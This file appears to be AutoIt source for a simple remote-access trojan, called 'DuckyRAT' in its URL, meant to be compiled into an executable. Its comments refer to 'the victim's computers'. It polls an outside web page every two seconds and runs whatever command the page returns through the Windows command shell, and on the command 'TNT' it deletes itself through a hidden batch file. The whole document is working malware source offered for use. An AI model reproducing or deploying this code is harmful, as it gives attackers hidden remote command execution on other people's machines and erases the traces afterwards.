;AUTOIT SCRIPT, COMPILE THIS INTO AN EXE FILE, VISIT https://www.autoitscript.com/site/autoit/downloads/ TO GET AUTOIT
;link to webpage is a link to an api page that displays the command you want to execute on the victim's computers, otherwise make the page display just "no" (without the quotes)
;made with ❤ by untitled

While 1
   Sleep(2000)
   loop()
WEnd

Func SelfDelete()
    Local $exe = @ScriptFullPath
    Local $bat = @TempDir & "\delete_self_" & @AutoItPID & ".bat"

    Local $text = '@echo off' & @CRLF & _
                  'timeout /t 2 /nobreak >nul' & @CRLF & _
                  'del /f /q "' & $exe & '"' & @CRLF & _
                  'del /f /q "%~f0"' & @CRLF

    If FileWrite($bat, $text) Then
        Run(@ComSpec & ' /c "' & $bat & '"', @TempDir, @SW_HIDE)
        Exit
    EndIf
EndFunc

; Call this at the point you want the app to remove itself:
SelfDelete()


Func loop()
   $oHTTP = ObjCreate("winhttp.winhttprequest.5.1")
   $oHTTP.Open("GET", "https://mr-ender8.github.io/DuckyRAT/", False)

   $oHTTP.Send()
   $oReceived = $oHTTP.ResponseText
   $oStatusCode = $oHTTP.Status

   If $oStatusCode == 200 then
	  If $oReceived == "no" Then
		 ;done
	  Elseif $oReceived == "TNT" Then
		 SelfDelete()
	  Else
		 ;run command
		 $CMD = $oReceived
		 RunWait(@ComSpec & " /c " & $CMD)
	  EndIf
   EndIf
EndFunc
